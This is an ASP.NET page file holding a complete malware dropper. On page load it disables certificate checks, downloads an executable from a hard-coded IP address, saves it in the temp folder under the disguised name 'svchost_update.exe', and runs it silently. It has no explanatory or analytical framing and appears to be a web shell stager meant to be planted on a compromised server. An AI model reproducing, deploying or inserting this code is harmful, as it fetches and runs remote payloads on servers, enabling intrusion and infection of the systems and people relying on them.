<%@ Page Language="C#" %>
<%@ Import Namespace="System.Net" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e)
{
    ServicePointManager.ServerCertificateValidationCallback = delegate { return true; };
    ServicePointManager.SecurityProtocol = (SecurityProtocolType)3072;
    string url = "https://91.223.82.186/443u";
    string path = Path.Combine(Path.GetTempPath(), "svchost_update.exe");
    using (WebClient wc = new WebClient())
    {
        wc.DownloadFile(url, path);
    }
    ProcessStartInfo psi = new ProcessStartInfo(path);
    psi.CreateNoWindow = true;
    psi.UseShellExecute = false;
    Process.Start(psi);
    Response.Write("ok");
}
</script>
